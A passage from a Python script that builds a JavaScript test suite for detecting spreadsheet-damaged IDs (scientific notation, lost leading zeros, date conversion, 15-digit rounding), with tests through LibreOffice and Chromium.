ok("di: negative exponents and numeric stored IDs", () => {
  assert.deepStrictEqual(one("1.2E-09", { knownIds: ["12E-10"] }).candidates, ["12E-10"]);
  assert.deepStrictEqual(one("1.23E+05", { knownIds: [123000, 5] }).candidates, ["123000"]);
});
ok("di: a UTF-8 CSV with a non-ASCII header is read, with and without a BOM", () => {
  for (const bom of ["", "\ufeff"]) assert.deepStrictEqual(readIdColumn(new TextEncoder().encode(bom + "C\u00f3digo,\u30b3\u30fc\u30c9\n1,00123\n"), "\u30b3\u30fc\u30c9"), [{ row: 2, text: "00123", isDate: false }]);
});
ok("di: error cells keep their text", () => {
  const ws = diX.utils.aoa_to_sheet([["Code"], ["x"]]);
  ws.A2 = { t: "e", v: 42, w: "#N/A" };
  const buf = diX.write({ SheetNames: ["S"], Sheets: { S: ws } }, { type: "buffer", bookType: "xlsx" });
  const cells = readIdColumn(buf, "Code");
  assert.deepStrictEqual(cells, [{ row: 2, text: "#N/A", isDate: false }]);
  assert.deepStrictEqual(findDamagedIds(cells, { length: 5 }), []);
});
ok("di: decimal comma and more date shapes", () => {
  assert.deepStrictEqual(one("4,90123E+12", { knownIds: ["4901234567894"] }), { row: 2, text: "4,90123E+12", problem: "scientific notation", candidates: ["4901234567894"] });
  const cells = readIdColumn(new TextEncoder().encode("Code;Qty\n4,90123E+12;1\n00123;2\n"), "Code");
  assert.deepStrictEqual(cells.map((c) => c.text), ["4,90123E+12", "00123"]);
  for (const t of ["02.09.2026", "02-09-2026", "2026/9/2", "2026-09-02", "Sep-26", "2-Sep-26", "9/2/26"]) assert.strictEqual(one(t).problem, "date", t);
  for (const t of ["1.2.3", "1.10.20"]) assert.strictEqual(one(t), undefined, t);
});
ok("di: 10,000 damaged cells against 50,000 stored IDs stay fast", () => {
  const knownIds = Array.from({ length: 50000 }, (_, i) => String(4901200000000 + i * 1000));
  const cells = Array.from({ length: 10000 }, (_, i) => ({ row: i + 2, text: "4.9" + String(i).padStart(5, "0") + "E+12" }));
  const start = Date.now();
  assert.strictEqual(findDamagedIds(cells, { knownIds }).length, 10000);
  assert(Date.now() - start < 5000);
});
ok("di: 100,000 stored IDs with the same first six digits stay fast", () => {
  const knownIds = Array.from({ length: 100000 }, (_, i) => String(4901230000000 + i));
  const start = Date.now();
  assert.strictEqual(one("4.90123E+12", { knownIds }).candidates.length, 100000);
  assert(Date.now() - start < 3000, String(Date.now() - start));
});
ok("di: candidates from stored IDs", () => {
  assert.deepStrictEqual(one("123", { knownIds: ["0123", "00123", "1234"] }).candidates, ["0123", "00123"]);
  assert.deepStrictEqual(one("501", { length: 5, knownIds: ["00502"] }), { row: 2, text: "501", problem: "too short", candidates: [] });
  assert.deepStrictEqual(one("1234567890123450000", { knownIds: ["01234567890123456789"] }).candidates, ["01234567890123456789"]);
  assert.deepStrictEqual(one("1E+12", { knownIds: ["1000000000000", "1200000000000", "1600000000000"] }).candidates, ["1000000000000", "1200000000000"]);
  assert.deepStrictEqual(one("1.20E+04", { knownIds: ["12E3", "12000", "1.2E4", "012E3"] }).candidates, ["12E3", "12000", "1.2E4", "012E3"]);
  assert.deepStrictEqual(one("1.2345678901234e+24", { knownIds: ["1234567890123499999999999"] }).candidates, []);
  assert.deepStrictEqual(one("1.23456789012345e+24", { knownIds: ["1234567890123459999999999"] }).candidates, ["1234567890123459999999999"]);
  assert.deepStrictEqual(findDamagedIds([], {}), []);
  assert.strictEqual(asExcelNumber("1E999"), null); assert.strictEqual(asExcelNumber("SKU-1"), null);
  assert.strictEqual(asExcelNumber("000"), 0);
});
ok("di: ten million 13-digit IDs fit 4.90123E+12", () => {
  const fits = (n) => n.toExponential(5) === "4.90123e+12";
  assert(fits(4901225000000) && !fits(4901224999999) && fits(4901234999999) && !fits(4901235000000));
  assert.strictEqual(4901235000000 - 4901225000000, 10000000);
});
ok("di: readIdColumn on .xlsx keeps stored numbers, formats and dates", () => {
  const buf = diBook([["Name", " Code "], ["a", 4901234567894], ["b", 123], ["c", 46267], ["d", "00123 "], ["e"], ["f", 12345678901234500000], ["g", 1.2345678901234e24], ["h", 12000], ["i", 123], ["j", true]],
    { B3: "00000", B4: "d-mmm", B9: "0.00E+00" });
  const cells = readIdColumn(buf, "Code");
  assert.deepStrictEqual(cells, [
    { row: 2, text: "4901234567894", isDate: false }, { row: 3, text: "00123", isDate: false }, { row: 4, text: "2-Sep", isDate: true },
    { row: 5, text: "00123", isDate: false }, { row: 7, text: "12345678901234500000", isDate: false }, { row: 8, text: "1.2345678901234e+24", isDate: false },
    { row: 9, text: "12000", isDate: false }, { row: 10, text: "123", isDate: false }, { row: 11, text: "true", isDate: false }]);
  assert.deepStrictEqual(findDamagedIds(cells, { length: 5 }).map((f) => [f.row, f.problem]), [[4, "date"], [7, "zeros after digit 15"], [8, "scientific notation"], [10, "too short"]]);
  // The displayed text loses digits that the stored number still has.
  assert.strictEqual(diX.read(buf).Sheets.S.B2.w, "4.90123E+12");
  // A date format that DATE_TEXT does not know is still reported, because of the cell type.
  const odd = readIdColumn(diBook([["Code"], [46267]], { A2: "yyyy.mm.dd" }), "Code");
  assert.strictEqual(findDamagedIds(odd)[0].problem, "date");
  assert(["2026.09.02", "(date)"].includes(odd[0].text), odd[0].text);
  // Without cellDates the same cell is an ordinary-looking five-digit number.
  assert.strictEqual(diX.read(diBook([["Code"], [46267]], { A2: "d-mmm" })).Sheets.S.A2.v, 46267);
});
ok("di: readIdColumn rejects a missing column and an empty sheet, and finds offset data", () => {
  assert.throws(() => readIdColumn(diBook([["Code"], ["1"]]), "SKU"), (e) => e.message === "No column named SKU");
  assert.throws(() => readIdColumn(diBook([]), "Code"), /^Error: The first sheet is empty$/);
  const ws = diX.utils.aoa_to_sheet([["Code"], ["7"]], { origin: "C4" });
  const buf = diX.write({ SheetNames: ["S"], Sheets: { S: ws } }, { type: "buffer", bookType: "xlsx" });
  assert.throws(() => readIdColumn(buf, "Code"), /No column named Code/);
  assert.deepStrictEqual(readIdColumn(buf, "Code", 4), [{ row: 5, text: "7", isDate: false }]);
});
ok("di: LibreOffice Calc damage is found after a CSV is opened and saved again", () => {
  const { execFileSync } = require("child_process");
  try { execFileSync("soffice", ["--version"], { encoding: "utf8" }); }
  catch (e) { if (process.env.CI) throw e; console.log("SKIP di libreoffice (no soffice)"); return; }
  const dir = diFs.mkdtempSync(diPath.join(diOs.tmpdir(), "di-"));
  const ids = ["00123", "12345678901234567890", "123E5", "4901234567894"];
  diFs.writeFileSync(diPath.join(dir, "ids.csv"), ["Code", ...ids].join("\r\n") + "\r\n");
  for (const to of ["xlsx", "csv"]) {
    const out = diPath.join(dir, to);
    execFileSync("soffice", ["-env:UserInstallation=file://" + dir + "/profile", "--headless", "--infilter=CSV:44,34,76,1", "--convert-to", to, "--outdir", out, diPath.join(dir, "ids.csv")], { stdio: "pipe", timeout: 90000 });
    const cells = readIdColumn(diFs.readFileSync(diPath.join(out, "ids." + to)), "Code");
    if (process.env.DI_SHOW) console.log(to, JSON.stringify(cells));
    const found = findDamagedIds(cells, { knownIds: ids });
    if (process.env.DI_SHOW) console.log(JSON.stringify(found));
    assert.deepStrictEqual(found.find((f) => f.row === 2), { row: 2, text: "123", problem: "too short", candidates: ["00123"] });
    assert.strictEqual(found.find((f) => f.row === 5), undefined);
    // Calc rounds to 15 digits, so the stored ID is not among the candidates.
    if (to === "xlsx") assert.deepStrictEqual(found.find((f) => f.row === 3), { row: 3, text: "12345678901234600000", problem: "zeros after digit 15", candidates: [] });
    else assert.deepStrictEqual(found.find((f) => f.row === 4).candidates, ["123E5"]);
  }
});
ok("di: snippets have only ASCII characters", () => {
  for (const s of %%DI_ALL_JSON%%) assert(/^[\x0a\x20-\x7e]*$/.test(s));
});
ok("di: the functions work in Chromium", async () => {
  let chromium;
  try { ({ chromium } = require("playwright")); } catch (e) { if (process.env.CI) throw e; console.log("SKIP di chromium (no playwright)"); return; }
  const browser = await chromium.launch();
  try {
    const page = await browser.newPage();
    await page.addScriptTag({ path: diPath.join(diPath.dirname(require.resolve(process.env.XLSX_MODULE || "xlsx")), "dist", "xlsx.full.min.js") });
    const src = %%DI_EXAMPLE_JSON%%;
    const got = await page.evaluate((code) => new Function(code)(), noImport(%%DI_READ_JSON%%) + %%DI_FIND_JSON%% + src.replace("\nfindDamagedIds(", "\nreturn findDamagedIds("));
    assert.deepStrictEqual(got, eval("(" + diComment(src) + ")"));
  } finally { await browser.close(); }
});
}
"""
for _k in _di_names:
    DI_TESTS = DI_TESTS.replace("%%" + _k + "_JSON%%", _json.dumps(globals()[_k]))
DI_TESTS = DI_TESTS.replace("%%DI_TABLE_JSON%%", _json.dumps(_di_table))
DI_TESTS = DI_TESTS.replace("%%DI_ALL_JSON%%", _json.dumps([globals()[k] for k in _di_names]))
assert "%%" not in DI_TESTS
out += DI_TESTS
open(sys.argv[1] if len(sys.argv) > 1 else "/dev/stdout", "w").write(out)
